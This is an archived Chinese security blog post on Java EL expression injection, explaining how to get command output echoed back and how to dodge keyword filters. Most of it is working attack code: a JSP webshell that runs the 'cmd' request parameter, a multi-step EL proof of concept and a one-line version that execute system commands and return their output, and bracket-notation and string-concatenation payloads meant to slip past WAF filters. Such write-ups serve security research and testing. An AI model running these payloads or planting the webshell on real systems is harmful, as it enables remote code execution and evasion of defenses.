---
title: EL表达式Trick
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/12/18/EL%E8%A1%A8%E8%BE%BE%E5%BC%8FTrick
published_at: '2025-12-18'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- trick
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:546aa455c7a00837085c807e57fd1f6f1e9a4b6b62f8316f94d50054396a0134
---

> **原文标题**：EL表达式Trick
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/12/18/EL%E8%A1%A8%E8%BE%BE%E5%BC%8FTrick>
> **发布日期**：2025-12-18 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[trick ↗](/categories/trick/)

ON THIS PAGE

发布2025.12.18

更新2025.12.18

阅读**约 3 分钟**

标签**1**

## EL表达式的回显问题

在EL表达式中，想要进行命令执行，只需要一下一行表达式即可

```java
${java.lang.Runtime.getRuntime().exec("calc");}
```

这句表达式作用相当于jsp的一句话木马，但是只是能做到检测和盲打，在一些不出网的情况下，我们没办法进行反弹shell，不方便于EL表达式的进一步利用

在我们常规的jsp回显马中是这样写的，通过`InputStream`接受`Runtime().exec('xxx').getInputStream`，来获取命令执行的输出，然后打印到response中，从而达到回显的目的

```java
<%
Process process = Runtime.getRuntime().exec(request.getParameter("cmd"));
//    System.out.println(process);
InputStream inputStream = process.getInputStream();
BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(inputStream));
String line;
while ((line = bufferedReader.readLine()) != null){
    response.getWriter().println(line);
}
%>
```

EL表达式的实现是由中间件Tomcat进行解析，然后进行反射调用，实际上的EL表达式只能写函数调用，并不能在EL表达式执行`new String()`、`int X`等定义与实例化操作

![EL表达式Trick](./images/01.webp)

在EL表达式中定义了11个隐式对象，使用这些隐式对象可以很方便地读取到Cookie、HTTP请求消息头字段、请求参数、Web应用程序中的初始化参数的信息

例如我们可以通过`pageContext`来保存属性

![EL表达式Trick](./images/02.webp)

那么想要实现EL表达式的回显问题，可以通过以下步骤进行回显：

1. 使用`pageContext`保存`Runtime#exec`的`inputStream`
2. 调用`inputStream#read`会将命令结果输入到`byte[]`中，我们需要找到一个`byte[]`对象
3. 反射创建一个`String`，将`byte[]`转化为`String`
4. 输出String

在平时使用中，我们知道可以通过`pageContext`对象保存属性

那么我们也可以通过`pageContext`来保存`Runtime().exec()`的`inputStream`

![EL表达式Trick](./images/03.webp)

![EL表达式Trick](./images/04.webp)

将`inputStream`保存到`pageContext`后，我们需要去寻找一个`byte[]`来接受`inputStream#read`返回的`byte[]`

![EL表达式Trick](./images/05.webp)

在EL表达式中，类加载的范围只有在以下四个包下：

因此我们在后续寻找利用类时，只能从这四个包下的类进行寻找

- `java.lang`
- `javax.servlet`
- `javax.servlet.http`
- `javax.servlet.jsp`

`java.nio.ByteBuffer`可以用来创建一个指定大小的`byte[]`，用法如下，因为`ByteBuffer.allocate`为静态调用，因此我们可以在EL表达式中使用

```java
ByteBuffer allocate = ByteBuffer.allocate(100); #静态调用
byte[] a = allocate.array();
```

但是在EL表达式中，类加载的范围只有在上面说过的四个包下，我们没办法直接调用，因此我们可以使用`Class.forName`进行实例化`ByteBuffer`类

能够接受`byte[]`后，我们就需要来反射获取一个`String`实例对象，将`byte[]`类型的数据转换成`String`，并输出到页面中

最终Poc如下

```java
${pageContext.setAttribute("inputStream",Runtime.getRuntime().exec("whoami").getInputStream())}

${Thread.sleep(1000)}

${pageContext.setAttribute("inputStreamAvailable",inputStream.available())}

${pageContext.setAttribute("byteBufferClass",Class.forName("java.nio.ByteBuffer"))}
${pageContext.setAttribute("allocateMethod",byteBufferClass.getMethod("allocate",Integer.TYPE))}
${pageContext.setAttribute("heapByteBuffer",allocateMethod.invoke(null,inputStreamAvailable))}

${pageContext.getAttribute("inputStream").read(heapByteBuffer.array(),0,inputStreamAvailable)}

${pageContext.setAttribute("byteArrType", heapByteBuffer.array().getClass())}

${pageContext.setAttribute("stringClass",Class.forName("java.lang.String"))}
${pageContext.setAttribute("stringConstructor",stringClass.getConstructor(byteArrType))}
${pageContext.setAttribute("stringRes",stringConstructor.newInstance(heapByteBuffer.array()))}

${pageContext.getAttribute("stringRes")}
```

![EL表达式Trick](./images/06.webp)

一句话版本如下

```java
${pageContext.setAttribute("inputStream", Runtime.getRuntime().exec("cmd /c dir").getInputStream());Thread.sleep(1000);pageContext.setAttribute("inputStreamAvailable", pageContext.getAttribute("inputStream").available());pageContext.setAttribute("byteBufferClass", Class.forName("java.nio.ByteBuffer"));pageContext.setAttribute("allocateMethod", pageContext.getAttribute("byteBufferClass").getMethod("allocate", Integer.TYPE));pageContext.setAttribute("heapByteBuffer", pageContext.getAttribute("allocateMethod").invoke(null, pageContext.getAttribute("inputStreamAvailable")));pageContext.getAttribute("inputStream").read(pageContext.getAttribute("heapByteBuffer").array(), 0, pageContext.getAttribute("inputStreamAvailable"));pageContext.setAttribute("byteArrType", pageContext.getAttribute("heapByteBuffer").array().getClass());pageContext.setAttribute("stringClass", Class.forName("java.lang.String"));pageContext.setAttribute("stringConstructor", pageContext.getAttribute("stringClass").getConstructor(pageContext.getAttribute("byteArrType")));pageContext.setAttribute("stringRes", pageContext.getAttribute("stringConstructor").newInstance(pageContext.getAttribute("heapByteBuffer").array()));pageContext.getAttribute("stringRes")}
```

## EL表达式Waf绕过

在EL表达式中，获取某个对象的属性有两种方法：

- class.value
- class[“value”]

如果想要去混淆的话，我们可以将函数名或者属性变成字符串，那么通过拼接混淆就比较简单了，例如：原本的payload是这样的

```java
"".getClass().forName("javax.script.ScriptEngineManager").newInstance().getEngineByName("JavaScript").eval("payload")
```

通过`class["value"]`这种方式，payload可以变成以下这样

其中每一个字符串都可以使用 `param.xxx` 的参数来替换，或者使用 el 表达式进行拼接转换，比如 ${“”“getClass”[param.a](param.b)param.c[parm.d](param.e)[param.f](param.g)}

```java
${""["getClass"]()["forName"]("javax.script.ScriptEngineManager")["newInstance"]()["getEngineByName"]("JavaScript")["eval"]("payload")}
```

这样在针对关键字的拦截时，我们可以将其替换

```java
"getClass"
//替换成
"get" += "Class"
```

## 参考文章

- [https://forum.butian.net/share/886（好兄弟发的）](https://forum.butian.net/share/886%EF%BC%88%E5%A5%BD%E5%85%84%E5%BC%9F%E5%8F%91%E7%9A%84%EF%BC%89)
- T3Sec（好兄弟的公众号）

[# trick](/tags/trick/)

[更新一篇
**TongWeb反序列化**](/2026/06/19/TongWeb%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)
[更早一篇
**Error Based XXE**](/2025/12/12/Error%20Based%20XXE/)
